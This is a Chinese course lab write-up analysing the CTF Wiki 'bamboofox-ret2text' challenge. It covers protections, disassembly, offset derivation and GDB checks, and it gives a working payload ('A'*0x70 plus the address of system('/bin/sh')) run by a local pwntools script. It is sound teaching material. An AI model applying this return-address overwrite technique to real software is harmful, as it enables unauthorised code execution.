# ret2text 阶段 1 分析

本文记录课程实验 2A 阶段 1 的本地分析与复现。题目来自 CTF Wiki 基础 ROP
页面使用的 `bamboofox-ret2text`，与课件第 17-25 页展示的程序一致。

**结论**：`main` 中的 `gets` 可越界覆盖保存的 `ebp` 与返回地址；填充
`0x6c + 4 = 0x70` 字节后，把返回地址改写为 `0x0804863a`（`secure()` 内部
调用 `system("/bin/sh")` 的代码位置），即可让本地题目进程进入 shell。
实际验证：`solve.py --check` 连续 5 次全部得到 `STAGE1_OK_42`。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `bamboofox-ret2text` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text/ret2text` |
| GitHub blob SHA-1 | `f65ebf1d79374eca0ca3892a3ec61f065feda047` |
| 下载日期（UTC） | 2026-11-29 |
| 文件大小 | 9915 字节 |
| SHA-256 | `edf54bc12bb24c98527541034f447569b432e49433f386ec066b9c8b9435e2c5` |

本地文件位于 `cases/ret2text/target/ret2text`。上游仓库未声明允许再分发的
许可证，因此该二进制不提交到本仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验（在项目根目录执行）：

```bash
mkdir -p cases/ret2text/target
curl -L -o cases/ret2text/target/ret2text \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text/ret2text
chmod +x cases/ret2text/target/ret2text
sha256sum cases/ret2text/target/ret2text
# 应输出 edf54bc12bb24c98527541034f447569b432e49433f386ec066b9c8b9435e2c5
```

用 `git hash-object` 核对下载内容与上游 blob 一致：

```text
f65ebf1d79374eca0ca3892a3ec61f065feda047
```

## 2. 文件与架构

```text
ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=4f13f004f23ea39d28ca91f2bb83110b4b73713f,
with debug_info, not stripped
```

- 32 位 i386，动态链接，只依赖 `libc.so.6`（`GLIBC_2.0`、`GLIBC_2.7`）。
- 未去除符号表，`main`、`secure` 等符号可直接读取，便于分析。
- 运行时环境：WSL2 / Ubuntu 22.04.5，glibc 2.35（`Ubuntu GLIBC 2.35-0ubuntu3.18`），
  GDB 12.1。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | 与本题无关；本题不修改 GOT。 |
| Stack Canary | 未启用 | 覆盖返回地址时没有保护值检查，溢出可直接生效。 |
| NX | 已启用 | 栈不可执行，不能执行写入栈上的 shellcode；但本题转向程序已有的 `.text` 代码，因此不受影响。 |
| PIE | 未启用 | 主程序代码地址固定（基址 `0x8048000`），`main`、`secure` 与 `0x0804863a` 在每次运行中不变。 |
| ASLR | 系统开启（`/proc/sys/kernel/randomize_va_space = 2`） | 栈与共享库地址随机；本题只使用固定的代码地址和固定偏移，不依赖栈地址，因此仍可稳定复现。 |

注意：GDB 默认对被调试进程关闭地址随机化（`Disabling randomization of
debuggee's virtual address space is on.`）。动态调试中的栈地址只用于计算
偏移，不应把某次运行的具体栈地址写进 payload。`solve.py` 的验证不经过
GDB，运行时 ASLR 保持开启。

`.text` 段映射为 `R E`（可读可执行），`.GNU_STACK` 为 `RW`（不可执行），
与 NX 已启用的结论一致。

## 4. 输入路径与漏洞成因

题目关键源码（上游 `ret2text.c`，仅摘录相关部分）：

```c
void secure(void)
{
    int secretcode, input;
    srand(time(NULL));

    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("/bin/sh");
}

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("There is something amazing here, do you know anything?\n");
    gets(buf);
    printf("Maybe I will tell you next time !");

    return 0;
}
```

`gets` 不检查目标缓冲区容量，读入直到换行或 EOF，因此可以写超过 `buf`
的 100 字节，越过缓冲区边界，覆盖栈上的保存数据。`main` 在 `gets` 之后
继续执行到 `leave; ret`，所以被覆盖的返回地址会在函数返回时被使用。

`main` 的关键反汇编（`objdump -d -M intel`）：

```asm
08048648 <main>:
 8048648: 55                    push   ebp
 8048649: 89 e5                 mov    ebp,esp
 804864b: 83 e4 f0              and    esp,0xfffffff0
 804864e: 83 c4 80              add    esp,0xffffff80
 ...
 80486a7: 8d 44 24 1c           lea    eax,[esp+0x1c]      ; s 的地址
 80486ab: 89 04 24              mov    DWORD PTR [esp],eax
 80486ae: e8 ad fd ff ff        call   8048460 <gets@plt>
 ...
 80486c4: c9                    leave
 80486c5: c3                    ret
```

输入路径可以概括为：

```text
main
  -> gets(buf)  写入 [esp+0x1c] 开始的栈缓冲区，无长度限制
  -> printf(...)
  -> leave; ret 使用当前栈帧上保存的返回地址
```

## 5. 目标代码与 ret2text 成立条件

`secure()` 从 `0x080485fd` 开始，长度为 75 字节。其反汇编中与
`system("/bin/sh")` 有关的部分：

```asm
08048632: 8b 45 f0      mov    eax,DWORD PTR [ebp-0x10]   ; input
08048635: 3b 45 f4      cmp    eax,DWORD PTR [ebp-0xc]    ; secretcode
08048638: 75 0c         jne    8048646 <secure+0x49>
0804863a: c7 04 24 63 87 04 08  mov DWORD PTR [esp],0x8048763   ; "/bin/sh"
08048641: e8 4a fe ff ff        call   8048490 <system@plt>
08048646: c9            leave
08048647: c3            ret
```

`0x0804863a` 位于 `secure()` 内部、随机数比较之后。直接跳到这条指令会：

1. 跳过 `srand`、`rand`、`scanf` 和 `cmp`，不需要知道或猜中随机数；
2. 由 `mov DWORD PTR [esp], 0x8048763` 把 `system` 的参数设为 `"/bin/sh"`；
3. 由 `call system@plt` 进入 `system`，启动题目进程的本地 shell。

`.rodata` 中 `0x08048763` 处的字节为 `/bin/sh`：

```text
8048758 03000000 01000200 2564002f 62696e2f
8048768 73680000 ...
```

即 `0x08048760` 是 `"%d"`，`0x08048763` 起是 `"/bin/sh"`。

**为什么属于 ret2text**：控制流转移的目标是主程序自身 `.text` 段中已有的
指令，而不是栈上的数据（ret2shellcode），也不是通过地址泄漏跳到 libc
中的函数（ret2libc）。虽然目标代码最终调用了 `system@plt`，但劫持点复用的
是题目已有的代码路径与固定地址。因此它是“返回地址指向已有代码”的
ret2text。

**栈对齐**：在 `main` 入口，调用者按 i386 SysV ABI 保持 16 字节对齐，
`call main` 压入返回地址后 `esp ≡ 12 (mod 16)`。`main` 执行
`push ebp`（`esp ≡ 8`）、`and esp,-16`（再减 8）、`add esp,-0x80` 后，
`esp = ebp - 0x88`，故 `s = esp + 0x1c = ebp - 0x6c`。`ret` 到
`0x0804863a` 时 `esp = ebp + 8 ≡ 0 (mod 16)`，随后 `call system` 压入
返回地址，`system` 入口的 `esp ≡ 12 (mod 16)`，满足常规调用约定。

`system` 的返回地址是 `0x08048646`（`secure+0x49`）。shell 退出后，
`leave` 会使用被覆盖的 `ebp`，进程可能崩溃；这不影响进入 shell 的
成功判定，也不是本阶段的验收依据。

## 6. 栈布局与偏移推导

### 6.1 可重复推导

以 `main` 入口时的 `esp = E`（`E ≡ 12 mod 16`）为基准：

| 指令 | 结果 |
| --- | --- |
| `push ebp` | `esp = E-4`，`ebp = E-4` |
| `and esp,0xfffffff0` | `esp = E-12`（低 4 位清零，再减 8） |
| `add esp,0xffffff80` | `esp = E-140 = ebp-0x88` |
| `lea eax,[esp+0x1c]` | `s = ebp-0x6c` |

因此：

- `s` 到保存的 `ebp` 的距离 = `0x6c`（108 字节）；
- 保存的 `ebp` 占 4 字节，返回地址在 `ebp+4`；
- 覆盖返回地址需要 `0x6c + 4 = 0x70`（112）字节填充。

### 6.2 GDB 实测

在 `call gets`（`0x080486ae`）处下断点，此时 `eax` 已保存 `s` 的地址：

```text
Breakpoint 1, 0x080486ae in main () at ret2text.c:24
s(eax) = 0xffffffffffffd28c
ebp    = 0xffffd2f8
ebp-s  = 0x6c (108)
saved ebp at 0xffffd2f8, return address at 0xffffd2fc
```

低 32 位地址为 `s = 0xffffd28c`、`ebp = 0xffffd2f8`，差值为 `0x6c`，
与 6.1 的推导一致。

### 6.3 栈布局

```text
高地址
+----------------------------+
| ...                        |
+----------------------------+
| main 的返回地址             |  ebp+4，payload 偏移 0x70
+----------------------------+
| 保存的 main ebp             |  ebp，   payload 偏移 0x6c
+----------------------------+
| 8 字节对齐间隙/填充          |  ebp-8 .. ebp
+----------------------------+
| char s[100]                |  ebp-0x6c .. ebp-8
|   s 起点 = ebp-0x6c        |
+----------------------------+
| 其余局部空间与调用参数区     |
+----------------------------+
| ...                        |  esp = ebp-0x88
+----------------------------+
低地址
```

payload 结构：

```text
"A" * 0x70       覆盖 s、间隙和保存的 ebp（最后 4 个 A 覆盖 saved ebp）
p32(0x0804863a)  覆盖 main 的返回地址
```

`p32` 在小端内存中写入 `3a 86 04 08`，其中不含换行字节 `0x0a`，
可以被 `gets` 作为一个完整行读入。

## 7. 复现脚本与验证

### 7.1 脚本

`cases/ret2text/solve.py` 使用 pwntools，仅启动本地题目进程。关键常量：

```python
BUF_TO_SAVED_EBP = 0x6C          # s 到保存的 ebp
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 0x70
TARGET_ADDR = 0x0804863A         # secure+0x3d: system("/bin/sh")
```

运行方式：

```bash
cd /mnt/d/security-labs/rop-2a-2026
source .venv/bin/activate
python cases/ret2text/solve.py --check    # 非交互验证
python cases/ret2text/solve.py            # 交互模式
```

`--check` 模式在获得 shell 后执行：

```sh
echo STAGE1_OK_$((40 + 2))
```

并核对输出中的 `STAGE1_OK_42`。这证明控制流确实进入了题目进程的
`system("/bin/sh")`，而不只是脚本进入了交互模式。脚本不声称获得宿主机
管理员权限；运行的 shell 属于当前用户启动的题目进程。

### 7.2 控制流验证

用 `0x70` 字节填充加 `p32(0x0804863a)` 作为输入，在 `0x0804863a` 处
下断点：

```text
Breakpoint 1, secure () at ret2text.c:13
hit target: eip = 0x804863a, esp = 0xffffd300
=> 0x804863a <secure+61>: movl   $0x8048763,(%esp)
   0x8048641 <secure+68>: call   0x8048490 <system@plt>
after mov: [esp] = 0x8048763: "/bin/sh"
after call: eip = 0x8048490
#0  0x08048490 in system@plt ()
#1  0x08048646 in secure () at ret2text.c:13
```

证明返回地址确实被改写，且执行顺序为
`mov [esp], "/bin/sh"` -> `call system@plt`。

### 7.3 实际结果

```text
[x] Starting local process '.../cases/ret2text/target/ret2text'
[+] Starting local process '.../cases/ret2text/target/ret2text': pid 4917
[+] 验证通过：本地题目进程执行了 echo STAGE1_OK_42
[*] Stopped process '.../cases/ret2text/target/ret2text' (pid 4917)
```

在 ASLR 开启（未使用 GDB）的情况下连续运行 5 次，结果为 5/5 通过。
本题只依赖固定代码地址与固定偏移，因此栈地址随机化不影响结果。

### 7.4 失败现象与修正

第一次做 `--check` 批量验证时，5 次中有 3 次未在超时内看到
`STAGE1_OK_42`：

```text
[!] 验证失败：未在超时内看到 STAGE1_OK_42
```

（这是当时脚本的输出；当前脚本会先打印具体原因，例如超时或 EOF，再打印
`[!] 验证失败`。）

定位过程：

1. GDB 已在同一 payload 下确认 `eip = 0x0804863a` 且进入 `system@plt`，
   说明地址与偏移不是失败原因。
2. 失败时进程仍存活，只是没有收到后续命令。
3. 用 `strace` 观察 `gets` 的底层读取：

   ```text
   read(0, "AAA\nBBBB\n", 4096) = 9
   ```

   `gets` 通过 stdio 一次读入 4096 字节，若 `echo` 行与 payload 同时
   到达，会被预读进 glibc 的输入缓冲区，`system("/bin/sh")` 启动后
   从文件描述符读不到这一行。

修正：不再在发送 payload 后立即发送命令，而是先等待 `gets` 之后的
`printf("Maybe I will tell you next time !")` 输出，确认 payload 已被
消费，再发送验证命令。修正后连续 5 次全部通过（5/5）。

这个问题属于验证脚本的输入时序/stdio 缓冲问题，不是栈溢出偏移或
控制流劫持失败。

## 8. 限制与结论失效条件

- 偏移和地址依赖该二进制的架构、编译参数与函数布局。重新编译、
  更换编译器/优化选项，或换成另一版本题目，都可能改变
  `s` 的位置和 `0x0804863a` 这个目标地址。
- 本题成立依赖 `No PIE`（代码地址固定）和 `No canary`。若开启 PIE，
  需要先获得运行时基址；若开启 canary，覆盖返回地址前会触发检查。
- ASLR 不影响本题，因为 payload 不使用栈或 libc 的运行时地址；但这
  不意味着 ASLR 没有开启。GDB 调试时默认关闭被调试进程的随机化，
  不能把调试中的栈地址当作稳定地址。
- 目标地址位于 `secure()` 内部，跳过了随机数校验；这是本题的特有
  布局，不能推广到其他程序。
- 题目进程使用系统 32 位 glibc（本环境为 2.35）。更换 libc 或动态
  加载器可能影响能否运行，但不影响本题基于固定 `.text` 地址的利用
  思路。
- 本实验只针对本地课程题目进程，不对真实系统、外部服务或他人设备
  运行；获得的 shell 权限与启动题目进程的用户相同。

## 9. 干净环境的复现步骤

```bash
# 1. 克隆仓库并进入目录
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026

# 2. 建立独立虚拟环境并安装依赖
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

# 3. 获取题目二进制并校验
mkdir -p cases/ret2text/target
curl -L -o cases/ret2text/target/ret2text \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text/ret2text
chmod +x cases/ret2text/target/ret2text
sha256sum cases/ret2text/target/ret2text
# 必须为 edf54bc12bb24c98527541034f447569b432e49433f386ec066b9c8b9435e2c5

# 4. 验证
python cases/ret2text/solve.py --check
```

## 10. 验收对照

| 阶段 1 验收项 | 对应内容 |
| --- | --- |
| 题目来源、版本、架构和哈希 | 第 1、2 节 |
| ELF、栈帧、返回地址与 `ret` 的关系 | 第 4、6 节 |
| NX、Canary、ASLR、PIE、RELRO 的影响 | 第 3 节 |
| 输入路径和越界写入原因 | 第 4 节 |
| 目标函数及其调用条件 | 第 5 节 |
| 覆盖距离来自实际调试或可重复推导 | 第 6.1、6.2 节 |
| 复现脚本只针对本地授权题目 | 第 7 节 |
| 成功、失败、修正和限制 | 第 7.2-7.4、8 节 |
| Git 提交只包含阶段 1 相关文件 | 提交前检查暂存区 |
| 远端提交号与本地源码对应 | 第 11 节；主体提交 `b0152d8` 已推送 `origin/main` |

## 11. 提交记录

- 阶段 1 主体提交：`b0152d8`（新增分析文档、复现脚本、校验和与来源记录）。
- 后续修正提交：payload 文档长度与 `--check` 错误处理，见
  `git log --oneline -- cases/ret2text`。
- 远端分支：`origin/main`；推送后用
  `git ls-remote origin refs/heads/main` 核对与本地 `HEAD` 一致。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 17-25 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text>
- 题目源码与参考脚本来自上述仓库（`ret2text.c`、`exploit.py`）；本文的
  偏移推导、GDB 验证、脚本与失败修正记录为本次实验实际完成。
